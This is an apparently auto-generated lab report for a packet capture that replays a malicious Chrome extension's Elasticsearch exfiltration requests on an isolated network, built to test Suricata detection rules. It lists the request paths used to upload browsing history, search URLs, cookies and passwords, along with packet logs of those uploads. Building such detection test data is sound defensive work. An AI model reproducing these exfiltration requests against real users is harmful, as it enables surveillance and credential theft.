# attack.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:59:01Z; regenerate with: cyberlab doc <lab> attack.pcap -->

All modes: /user/data, /history/data (search URLs), /cookies/data, /credentials/data, /router|js|dom/data/_search on 9200; rules 1092310, 1092311, 1092312 fire.

| | |
|---|---|
| Mission | Chrome extension (nigamaviral/Malicious-Browser-Extension) uploading browsing history and search URLs to its Elasticsearch backend, and normal Elasticsearch use on the same port |
| Standards | [T1176](https://attack.mitre.org/techniques/T1176/) |
| Lab | `t1176-extension` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:54:24Z |
| Frames | 102 (ether, pcap) |
| Duration | 1.607616 second (first packet 2026-12-05 20:54:18.493399 UTC) |
| Size | 14532 bytes |
| SHA-256 | `cea31a9e572b8ace327d50dbac8417fa33c40c7326757a6f2357319f3b2dcc36` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.27.0.2`** (lab service `generator`, `python:3.12-slim`) attacks **Victim `172.27.0.1`** (lab service `victim`, `nginx:1.27-alpine`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.27.0.2<br/>service generator<br/>python:3.12-slim"]
    n1["Victim<br/>172.27.0.1<br/>service victim<br/>nginx:1.27-alpine"]
  end
  n0 -- "60 frames" --> n1
  n1 -- "42 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.27.0.2` | `72:37:91:65:81:f7` | `generator` (`python:3.12-slim`) | 60 | 42 | Docker, while the lab ran |
| Victim | `172.27.0.1` | `ce:27:9e:68:ea:3e` | `victim` (`nginx:1.27-alpine`) | 42 | 60 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1176](https://attack.mitre.org/techniques/T1176/) | Software Extensions (attack.mitre.org |
| Other | — | the dataset's "Browser Extensions") |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** extension/background.js of github.com/nigamaviral/Malicious-Browser-Extension (createRecord, getHistory, timerEvent, onSendHeaders cookie listener, credential port listener, injectionEvent) → a stdlib client replays those XHR requests (same paths, JSON bodies, headers) against nginx standing in for Elasticsearch

## What it contains

- **Protocol:** HTTP/1.1 over TCP 9200 (the extension's baseURL port)
- **Made for:** suricata-rule-generator (issue #91 batch 2, writer suricata-G3): test_rule.sh for rules 1092310-1092312
- **Mission scope:** HTTP exfiltration requests of the Malicious-Browser-Extension background script to an Elasticsearch REST API, for Suricata rules 1092310, 1092311, 1092312
- **Requested:** 2026-12-05: suricata-G3 request → attack.pcap, benign.pcap

### Exchange

30 of 102 frames, in order (TCP SYN/ACK, FIN and ACK segments without payload left out), from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.27.0.2
  participant p1 as Victim<br/>172.27.0.1
  p0->>p1: [1] 0.000 s TCP 44204 → 9200 [SYN]
  p0->>p1: [4] 0.000 s TCP POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f708192…
  p0->>p1: [6] 0.000 s HTTP/JSON POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f…
  p1-->>p0: [8] 0.000 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [13] 0.201 s TCP 44214 → 9200 [SYN]
  p0->>p1: [16] 0.201 s TCP POST /history/data/ HTTP/1.1
  p0->>p1: [18] 0.201 s HTTP/JSON POST /history/data/ HTTP/1.1 , JSON (applicati…
  p1-->>p0: [20] 0.201 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [25] 0.402 s TCP 44220 → 9200 [SYN]
  p0->>p1: [28] 0.402 s HTTP GET /router/data/_search HTTP/1.1
  p1-->>p0: [30] 0.402 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [35] 0.603 s TCP 44226 → 9200 [SYN]
  p0->>p1: [38] 0.603 s TCP POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f70819…
  p0->>p1: [40] 0.603 s HTTP/JSON POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6…
  p1-->>p0: [42] 0.603 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [47] 0.804 s TCP 44238 → 9200 [SYN]
  p0->>p1: [50] 0.804 s TCP POST /cookies/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f70…
  p0->>p1: [52] 0.804 s HTTP/JSON POST /cookies/data/5e1f9a2c3b4d6e7f8091a2b3c4d…
  p1-->>p0: [54] 0.804 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [59] 1.005 s TCP 44240 → 9200 [SYN]
  p0->>p1: [62] 1.005 s TCP POST /credentials/data/ HTTP/1.1
  p0->>p1: [64] 1.005 s HTTP/JSON POST /credentials/data/ HTTP/1.1 , JSON (appli…
  p1-->>p0: [66] 1.005 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [71] 1.205 s TCP 44242 → 9200 [SYN]
  p0->>p1: [74] 1.205 s HTTP GET /js/data/_search?q=data.userid:5e1f9a2c3b4d6e7f…
  p1-->>p0: [76] 1.205 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [81] 1.406 s TCP 44256 → 9200 [SYN]
  p0->>p1: [84] 1.406 s HTTP GET /dom/data/_search?q=data.userid:5e1f9a2c3b4d6e7…
  p1-->>p0: [86] 1.406 s HTTP/JSON HTTP/1.1 200 OK , JSON (application/json)
  p0->>p1: [91] 1.607 s TCP 44266 → 9200 [SYN]
  Note over p0,p1: 72 more frame(s) not drawn, 69 of them TCP SYN/ACK, FIN and ACK segments without payload
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.1 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.1", "0.2", "0.3", "0.4", "0.5", "0.6", "0.7", "0.8", "0.9", "1", "1.1", "1.2", "1.3", "1.4", "1.5", "1.6"]
  y-axis "frames"
  bar [12, 0, 12, 0, 10, 0, 12, 0, 12, 0, 12, 0, 10, 0, 10, 0, 12]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "TCP" : 84
  "HTTP/JSON" : 15
  "HTTP" : 3
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:102 bytes:12876
  ip                                     frames:102 bytes:12876
    tcp                                  frames:102 bytes:12876
      http                               frames:18 bytes:4877
        json                             frames:15 bytes:3561
          tcp.segments                   frames:6 bytes:1383
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.27.0.2           <-> 172.27.0.1                42 4428 bytes      60 8448 bytes     102 12 kB         0.000000000         1.6076
```

Packets (first 40 of 102) (`tshark -n -r attack.pcap`):

```text
    1   0.000000   172.27.0.2 → 172.27.0.1   TCP 74 44204 → 9200 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3200366920 TSecr=0 WS=1024
    2   0.000014   172.27.0.1 → 172.27.0.2   TCP 74 9200 → 44204 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1272715932 TSecr=3200366920 WS=1024
    3   0.000025   172.27.0.2 → 172.27.0.1   TCP 66 44204 → 9200 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3200366920 TSecr=1272715932
    4   0.000067   172.27.0.2 → 172.27.0.1   TCP 477 POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f HTTP/1.1  [TCP segment of a reassembled PDU]
    5   0.000069   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44204 [ACK] Seq=1 Ack=412 Win=65536 Len=0 TSval=1272715932 TSecr=3200366920
    6   0.000081   172.27.0.2 → 172.27.0.1   HTTP/JSON 282 POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f HTTP/1.1 , JSON (application/json)
    7   0.000083   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44204 [ACK] Seq=1 Ack=628 Win=65536 Len=0 TSval=1272715932 TSecr=3200366920
    8   0.000143   172.27.0.1 → 172.27.0.2   HTTP/JSON 242 HTTP/1.1 200 OK , JSON (application/json)
    9   0.000162   172.27.0.2 → 172.27.0.1   TCP 66 44204 → 9200 [ACK] Seq=628 Ack=177 Win=64512 Len=0 TSval=3200366921 TSecr=1272715933
   10   0.000319   172.27.0.2 → 172.27.0.1   TCP 66 44204 → 9200 [FIN, ACK] Seq=628 Ack=177 Win=64512 Len=0 TSval=3200366921 TSecr=1272715933
   11   0.000329   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44204 [FIN, ACK] Seq=177 Ack=629 Win=65536 Len=0 TSval=1272715933 TSecr=3200366921
   12   0.000338   172.27.0.2 → 172.27.0.1   TCP 66 44204 → 9200 [ACK] Seq=629 Ack=178 Win=64512 Len=0 TSval=3200366921 TSecr=1272715933
   13   0.200838   172.27.0.2 → 172.27.0.1   TCP 74 44214 → 9200 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3200367121 TSecr=0 WS=1024
   14   0.200859   172.27.0.1 → 172.27.0.2   TCP 74 9200 → 44214 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1272716133 TSecr=3200367121 WS=1024
   15   0.200871   172.27.0.2 → 172.27.0.1   TCP 66 44214 → 9200 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3200367121 TSecr=1272716133
   16   0.200905   172.27.0.2 → 172.27.0.1   TCP 417 POST /history/data/ HTTP/1.1  [TCP segment of a reassembled PDU]
   17   0.200909   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44214 [ACK] Seq=1 Ack=352 Win=65536 Len=0 TSval=1272716133 TSecr=3200367121
   18   0.200921   172.27.0.2 → 172.27.0.1   HTTP/JSON 369 POST /history/data/ HTTP/1.1 , JSON (application/json)
   19   0.200922   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44214 [ACK] Seq=1 Ack=655 Win=65536 Len=0 TSval=1272716133 TSecr=3200367121
   20   0.201046   172.27.0.1 → 172.27.0.2   HTTP/JSON 242 HTTP/1.1 200 OK , JSON (application/json)
   21   0.201120   172.27.0.2 → 172.27.0.1   TCP 66 44214 → 9200 [ACK] Seq=655 Ack=177 Win=64512 Len=0 TSval=3200367121 TSecr=1272716133
   22   0.201353   172.27.0.2 → 172.27.0.1   TCP 66 44214 → 9200 [FIN, ACK] Seq=655 Ack=177 Win=64512 Len=0 TSval=3200367122 TSecr=1272716133
   23   0.201385   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44214 [FIN, ACK] Seq=177 Ack=656 Win=65536 Len=0 TSval=1272716134 TSecr=3200367122
   24   0.201411   172.27.0.2 → 172.27.0.1   TCP 66 44214 → 9200 [ACK] Seq=656 Ack=178 Win=64512 Len=0 TSval=3200367122 TSecr=1272716134
   25   0.401836   172.27.0.2 → 172.27.0.1   TCP 74 44220 → 9200 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3200367322 TSecr=0 WS=1024
   26   0.401854   172.27.0.1 → 172.27.0.2   TCP 74 9200 → 44220 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1272716334 TSecr=3200367322 WS=1024
   27   0.401864   172.27.0.2 → 172.27.0.1   TCP 66 44220 → 9200 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3200367322 TSecr=1272716334
   28   0.401887   172.27.0.2 → 172.27.0.1   HTTP 355 GET /router/data/_search HTTP/1.1 
   29   0.401888   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44220 [ACK] Seq=1 Ack=290 Win=65536 Len=0 TSval=1272716334 TSecr=3200367322
   30   0.402022   172.27.0.1 → 172.27.0.2   HTTP/JSON 242 HTTP/1.1 200 OK , JSON (application/json)
   31   0.402057   172.27.0.2 → 172.27.0.1   TCP 66 44220 → 9200 [ACK] Seq=290 Ack=177 Win=64512 Len=0 TSval=3200367322 TSecr=1272716334
   32   0.402168   172.27.0.2 → 172.27.0.1   TCP 66 44220 → 9200 [FIN, ACK] Seq=290 Ack=177 Win=64512 Len=0 TSval=3200367323 TSecr=1272716334
   33   0.402196   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44220 [FIN, ACK] Seq=177 Ack=291 Win=65536 Len=0 TSval=1272716335 TSecr=3200367323
   34   0.402220   172.27.0.2 → 172.27.0.1   TCP 66 44220 → 9200 [ACK] Seq=291 Ack=178 Win=64512 Len=0 TSval=3200367323 TSecr=1272716335
   35   0.602754   172.27.0.2 → 172.27.0.1   TCP 74 44226 → 9200 [SYN] Seq=0 Win=64240 Len=0 MSS=1460 SACK_PERM TSval=3200367523 TSecr=0 WS=1024
   36   0.602783   172.27.0.1 → 172.27.0.2   TCP 74 9200 → 44226 [SYN, ACK] Seq=0 Ack=1 Win=65160 Len=0 MSS=1460 SACK_PERM TSval=1272716535 TSecr=3200367523 WS=1024
   37   0.602801   172.27.0.2 → 172.27.0.1   TCP 66 44226 → 9200 [ACK] Seq=1 Ack=1 Win=64512 Len=0 TSval=3200367523 TSecr=1272716535
   38   0.602846   172.27.0.2 → 172.27.0.1   TCP 484 POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f/_update HTTP/1.1  [TCP segment of a reassembled PDU]
   39   0.602853   172.27.0.1 → 172.27.0.2   TCP 66 9200 → 44226 [ACK] Seq=1 Ack=419 Win=65536 Len=0 TSval=1272716535 TSecr=3200367523
   40   0.602872   172.27.0.2 → 172.27.0.1   HTTP/JSON 101 POST /user/data/5e1f9a2c3b4d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f/_update HTTP/1.1 , JSON (application/json)
… 62 more
```

</details>

## Mechanism: Malicious-Browser-Extension data upload to Elasticsearch

**Who is who:** the attacker side is the lab's `generator` service, replaying the extension's background-script requests (the infected browser); the collection server is the `victim` service, nginx standing in for the attacker's Elasticsearch on TCP 9200. Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant B as generator (infected Chrome extension)
  participant E as victim (Elasticsearch stand-in :9200)
  B->>E: POST /user/data/<userid> {"info":{...}}
  B->>E: POST /history/data/ {"url":["<ms>:   https://www.google.com/search?q=..."],"userid":...}
  loop every 60 s
    B->>E: GET /router/data/_search, POST /user/data/<userid>/_update {"doc":{"last_seen":...}}
  end
  B->>E: POST /cookies/data/<userid><hash>, POST /credentials/data/
  loop every 30 s
    B->>E: GET /js/data/_search?q=data.userid:..., GET /dom/data/_search?q=...
  end
```

The extension (installed unpacked in Chrome) reads chrome.history on every completed navigation and posts the visited URLs, search-engine queries included, to a fixed Elasticsearch REST endpoint with XMLHttpRequest. Each history entry is written as "<lastVisitTime ms>:   <url>" (three spaces) under the index path /history/data/. Cookies and typed passwords go to /cookies/data/ and /credentials/data/, and the extension polls /router/data/_search, /js/data/_search and /dom/data/_search for redirect and injection orders. A detector keys on these fixed index paths combined with the JSON shapes the script builds.

### In this trace

```mermaid
sequenceDiagram
  participant B as generator
  participant E as victim
  B->>E: 9 requests (record, 2 history uploads, heartbeat, router poll, cookie, credential, js and dom polls)
```

Rules 1092310 (history upload), 1092311 (cookie/credential upload) and 1092312 (order polls) fire. Lab capture; the request bytes follow background.js, the client is a stdlib emulator.

### References

- [nigamaviral/Malicious-Browser-Extension background.js](https://github.com/nigamaviral/Malicious-Browser-Extension/blob/master/extension/background.js) — request paths and JSON bodies
- [T1176](https://attack.mitre.org/techniques/T1176/) — Software Extensions

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "tcp.port == 9200 && http.request", "min": 9, "claim": "all requests go to the Elasticsearch port 9200"},
  {"filter": "http.request.method == \"POST\" && http.request.uri == \"/history/data/\"", "min": 2, "claim": "getHistory: browsing history (search URLs) posted to /history/data/"},
  {"filter": "http.request.uri contains \"/cookies/data/\" || http.request.uri contains \"/credentials/data/\"", "min": 2, "claim": "cookie and credential uploads"},
  {"filter": "http.request.uri contains \"/router/data/_search\" || http.request.uri contains \"/js/data/_search\" || http.request.uri contains \"/dom/data/_search\"", "min": 3, "claim": "timerEvent and injectionEvent polls"},
  {"filter": "http.response", "min": 9},
  {"filter": "http", "min": 1, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 102 frames (1..10000)
- PASS 'tcp.port == 9200 && http.request' matches 9 frame(s), expected 9..∞ [claim: all requests go to the Elasticsearch port 9200]
- PASS 'http.request.method == "POST" && http.request.uri == "/history/data/"' matches 2 frame(s), expected 2..∞ [claim: getHistory: browsing history (search URLs) posted to /history/data/]
- PASS 'http.request.uri contains "/cookies/data/" || http.request.uri contains "/credentials/data/"' matches 2 frame(s), expected 2..∞ [claim: cookie and credential uploads]
- PASS 'http.request.uri contains "/router/data/_search" || http.request.uri contains "/js/data/_search" || http.request.uri contains "/dom/data/_search"' matches 3 frame(s), expected 3..∞ [claim: timerEvent and injectionEvent polls]
- PASS 'http.response' matches 9 frame(s), expected 9..∞
- PASS 'http' matches 18 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 8 checks, PASS"]
  s6["out/attack.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — real server replies; request bytes from the extension's source
- **Server/client:** nginx:1.27-alpine (JSON 200 to everything) as the Elasticsearch stand-in; python:3.12-slim stdlib client
- **Command:** `cyberlab run <lab> attack`
- **Environment:** `MODE=attack`, `PCAP=attack`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack.pcap tcp port 9200` (network of `service:victim`) |
| generator | `python:3.12-slim` | `python /lab/client.py victim /lab/payloads/attack.jsonl` |
| victim | `nginx:1.27-alpine` | the image's default command |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `nginx:1.27-alpine` | `sha256:96868d9fa38f` | `nginx@sha256:65645c7bb6a0661892a8b03b89d0743208a18dd2f3f17a54ef4b76fb8e2f2a10` | linux/arm64/v8 |
| `python:3.12-slim` | `sha256:ff710677e697` | `python@sha256:aa943ce411423c7582288f18707ff66eddcbaeb510502d747a72aeb34f30d159` | linux/arm64/v8 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`client.py`](../client.py) | `c99fd9481b2822fc…` | same |
| [`docker-compose.yml`](../docker-compose.yml) | `e60fd78fefbc3442…` | same |
| [`nginx.conf`](../nginx.conf) | `84e0b40332098971…` | same |
| [`payloads/attack.jsonl`](../payloads/attack.jsonl) | `f793bcc8fe6747be…` | same |
| [`payloads/benign.jsonl`](../payloads/benign.jsonl) | `fdb20a7ade174ec5…` | same |

Generator output (last 9 lines of [`attack.generator.log`](attack.generator.log)):

```text
createRecord: 200
getHistory-search: 200
timerEvent-router: 200
timerEvent-heartbeat: 200
cookie-leak: 200
credential-leak: 200
injection-js: 200
injection-dom: 200
getHistory-2: 200
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`t1176-extension`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack` with the copy as `<lab-dir>`. It regenerates `out/attack.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
